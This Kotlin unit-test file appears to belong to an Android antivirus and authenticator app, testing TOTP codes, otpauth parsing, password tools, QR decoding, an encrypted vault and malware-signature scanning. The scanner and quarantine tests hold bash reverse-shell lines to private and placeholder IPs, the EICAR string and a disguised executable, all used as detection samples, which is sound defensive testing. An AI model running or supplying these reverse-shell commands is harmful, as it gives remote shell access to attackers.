package dev.bloodstone.av

import com.google.zxing.BarcodeFormat
import com.google.zxing.qrcode.QRCodeWriter
import dev.bloodstone.av.core.Algorithm
import dev.bloodstone.av.core.Checksums
import dev.bloodstone.av.core.PasswordTools
import dev.bloodstone.av.core.QrDecode
import dev.bloodstone.av.core.Signatures
import dev.bloodstone.av.core.Totp
import dev.bloodstone.av.data.KeystoreBox
import dev.bloodstone.av.data.LastScan
import dev.bloodstone.av.data.Level
import dev.bloodstone.av.data.FileItem
import dev.bloodstone.av.data.Quarantine
import dev.bloodstone.av.data.ScanStore
import dev.bloodstone.av.data.SecretBox
import dev.bloodstone.av.data.Vault
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.nio.file.Files
import javax.crypto.KeyGenerator

class TotpTest {
    // RFC 6238 Appendix B.
    private val sha1 = "12345678901234567890".toByteArray()
    private val sha256 = "12345678901234567890123456789012".toByteArray()
    private val sha512 = "1234567890123456789012345678901234567890123456789012345678901234".toByteArray()

    @Test fun rfc6238Vectors() {
        val cases = listOf(59L to listOf("94287082", "46119246", "90693936"), 1111111109L to listOf("07081804", "68084774", "25091201"),
            1234567890L to listOf("89005924", "91819424", "93441116"), 20000000000L to listOf("65353130", "77737706", "47863826"))
        for ((t, want) in cases) {
            assertEquals(want[0], Totp.hotp(sha1, t / 30, 8, Algorithm.SHA1))
            assertEquals(want[1], Totp.hotp(sha256, t / 30, 8, Algorithm.SHA256))
            assertEquals(want[2], Totp.hotp(sha512, t / 30, 8, Algorithm.SHA512))
        }
    }

    @Test fun base32RoundTrip() {
        assertArrayEquals("Hello!".toByteArray(), Totp.base32Decode("JBSWY3DPEE======"))
        assertArrayEquals("Hello!".toByteArray(), Totp.base32Decode("jbsw y3dp-ee"))
        assertEquals("JBSWY3DPEE", Totp.base32Encode("Hello!".toByteArray()).trimEnd('='))
        assertNull(Totp.base32Decode("not base32 1"))
    }

    @Test fun otpauthParsing() {
        val a = Totp.parseOtpauth("otpauth://totp/GitHub:alice%40example.com?secret=JBSWY3DPEHPK3PXP&issuer=GitHub&digits=6&period=30")
        assertEquals("GitHub", a.issuer)
        assertEquals("alice@example.com", a.name)
        assertEquals(6, a.digits)
        val b = Totp.parseOtpauth("otpauth://totp/Acme?secret=JBSWY3DPEHPK3PXP&algorithm=SHA256&digits=8&period=60")
        assertEquals(Algorithm.SHA256, b.algorithm)
        assertEquals(8, b.code(0).length)
        assertEquals(60, b.remaining(0))
        assertThrows(IllegalArgumentException::class.java) { Totp.parseOtpauth("otpauth://hotp/x?secret=JBSWY3DPEHPK3PXP") }
        assertThrows(IllegalArgumentException::class.java) { Totp.parseOtpauth("otpauth-migration://offline?data=abc") }
        assertThrows(IllegalArgumentException::class.java) { Totp.parseOtpauth("https://example.com") }
        assertEquals("Mail", Totp.parseInput("Mail", "", "jbsw y3dp ehpk 3pxp").issuer)
    }
}

class SignaturesTest {
    private val sig = Signatures(File("../../signatures/builtin.json").readText())
    private fun scan(name: String, body: ByteArray) = sig.scan(name, ByteArrayInputStream(body))

    @Test fun eicarIsThreat() {
        val eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}\$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*"
        assertEquals(Signatures.Verdict.THREAT, scan("eicar.com", eicar.toByteArray()).verdict)
        // Also inside other content (pattern, not just hash).
        val r = scan("notes.txt", ("hello\n$eicar\nbye").toByteArray())
        assertEquals(Signatures.Verdict.THREAT, r.verdict)
        assertEquals("Test.EICAR", r.threat)
    }

    @Test fun reverseShellIsThreat() =
        assertEquals(Signatures.Verdict.THREAT, scan("x.sh", ("#!/bin/sh\nbash -i >& /dev/" + "tcp/10.0.0.1/4444 0>&1\n").toByteArray()).verdict)

    @Test fun disguisedProgramIsSuspicious() {
        val mz = byteArrayOf('M'.code.toByte(), 'Z'.code.toByte(), 0x90.toByte(), 0) + ByteArray(256)
        assertEquals(Signatures.Verdict.SUSPICIOUS, scan("invoice.pdf.exe", mz).verdict)
        // A program behind a document extension is noted; with an RTL-override name it crosses the threshold.
        assertTrue(scan("photo.jpg", mz).reasons.any { "disguised" in it })
        assertEquals(Signatures.Verdict.SUSPICIOUS, scan("photo\u202egpj.jpg", mz).verdict)
    }

    @Test fun ordinaryFilesAreClean() {
        assertEquals(Signatures.Verdict.CLEAN, scan("readme.txt", "Just some notes about the project.".toByteArray()).verdict)
        assertEquals(Signatures.Verdict.CLEAN, scan("blank.bin", ByteArray(4096)).verdict)
    }
}

class ToolsTest {
    @Test fun generatorRespectsOptions() {
        repeat(50) {
            val p = PasswordTools.generate(PasswordTools.Options(length = 24, symbols = false, avoidAmbiguous = true))
            assertEquals(24, p.length)
            assertTrue(p.all { it.isLetterOrDigit() })
            assertFalse(p.any { it in "0O1lI" })
            assertTrue(p.any { it.isDigit() } && p.any { it.isUpperCase() } && p.any { it.isLowerCase() })
        }
    }

    @Test fun strengthOrdering() {
        assertEquals(PasswordTools.Strength.VERY_WEAK, PasswordTools.strength("password").second)
        assertTrue(PasswordTools.strength("correct-Horse-battery-staple-91").second >= PasswordTools.Strength.STRONG)
        assertTrue(PasswordTools.strength("aaaaaaaaaaaa").first < PasswordTools.strength("q8#Lw2!vZ0pR").first)
    }

    @Test fun checksumsMatchKnownValues() {
        val c = Checksums.of(ByteArrayInputStream("abc".toByteArray()))
        assertEquals("900150983cd24fb0d6963f7d28e17f72", c.md5)
        assertEquals("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", c.sha256)
        assertEquals(3, c.size)
        assertEquals("SHA-256", c.matches("BA7816BF 8F01CFEA414140DE5DAE2223B00361A396177A9CB410FF61F20015AD"))
        assertNull(c.matches("deadbeef"))
    }
}

class QrTest {
    private fun render(text: String, invert: Boolean = false): Triple<Int, Int, IntArray> {
        val m = QRCodeWriter().encode(text, BarcodeFormat.QR_CODE, 300, 300)
        val px = IntArray(m.width * m.height) { i ->
            val dark = m.get(i % m.width, i / m.width) != invert
            if (dark) 0xFF000000.toInt() else 0xFFFFFFFF.toInt()
        }
        return Triple(m.width, m.height, px)
    }

    @Test fun decodesQrToAccount() {
        val uri = "otpauth://totp/Example:bob?secret=JBSWY3DPEHPK3PXP&issuer=Example"
        val (w, h, px) = render(uri)
        val a = Totp.parseOtpauth(QrDecode.decode(w, h, px))
        assertEquals("Example", a.issuer)
        assertEquals("bob", a.name)
    }

    @Test fun decodesInvertedQr() {
        val (w, h, px) = render("otpauth://totp/Dark?secret=JBSWY3DPEHPK3PXP", invert = true)
        assertTrue(QrDecode.decode(w, h, px).startsWith("otpauth://"))
    }

    @Test fun blankImageGivesFriendlyError() {
        val e = assertThrows(IllegalArgumentException::class.java) { QrDecode.decode(50, 50, IntArray(2500) { -1 }) }
        assertTrue(e.message!!.contains("No QR code"))
    }
}

class StorageTest {
    private val tmp: File = Files.createTempDirectory("bs").toFile()

    /** Same AES-GCM as the Keystore box, with a software key. */
    private class SoftBox : SecretBox {
        val key = KeyGenerator.getInstance("AES").apply { init(256) }.generateKey()
        override fun seal(plain: ByteArray) = KeystoreBox.gcmSeal(key, plain)
        override fun open(sealed: ByteArray) = KeystoreBox.gcmOpen(key, sealed)
    }

    @Test fun vaultEncryptsAndRoundTrips() {
        val box = SoftBox()
        val f = File(tmp, "v.vault")
        val v = Vault(f, box)
        val a = Totp.fromBase32("GitHub", "alice", "JBSWY3DPEHPK3PXP")
        v.add(a)
        v.add(Totp.fromBase32("Mail", "", "GEZDGNBVGY3TQOJQ"))
        assertThrows(IllegalArgumentException::class.java) { v.add(a) }
        val raw = String(f.readBytes(), Charsets.ISO_8859_1)
        assertFalse(raw.contains("GitHub") || raw.contains("JBSWY3DP"))
        val loaded = Vault(f, box).load()
        assertEquals(2, loaded.size)
        assertEquals(a.code(1_700_000_000), loaded[0].code(1_700_000_000))
        assertEquals(1, v.remove(0).size)
        // A different key can't open it.
        assertThrows(Exception::class.java) { Vault(f, SoftBox()).load() }
    }

    @Test fun quarantineEncodesAndRestores() {
        val q = Quarantine(File(tmp, "q"))
        val body = ("bash -i >& /dev/" + "tcp/1.2.3.4/80").toByteArray()
        val item = q.add("x.sh", "Script.Shell.ReverseShell", "content://parent", ByteArrayInputStream(body))
        val stored = File(tmp, "q/${item.id}.bsq").readBytes()
        assertFalse(stored.contentEquals(body))
        assertEquals(1, q.list().size)
        val out = ByteArrayOutputStream()
        q.restore(item.id, out)
        assertArrayEquals(body, out.toByteArray())
        assertTrue(q.list().isEmpty())
    }

    @Test fun scanStoreRoundTrips() {
        val s = ScanStore(File(tmp, "last.json"))
        val scan = LastScan(1, 120, 40, emptyList(),
            listOf(FileItem("u1", "p", "a.exe", Level.THREAT, "T", listOf("r")), FileItem("u2", "p", "b", Level.SUSPICIOUS, "S", emptyList(), "q1")), true)
        s.save(scan)
        val l = s.load()
        assertNotNull(l)
        assertEquals(scan, l)
        assertEquals(1, l!!.threats)
        assertEquals(0, l.toReview)
        assertEquals(1, l.quarantined)
    }
}
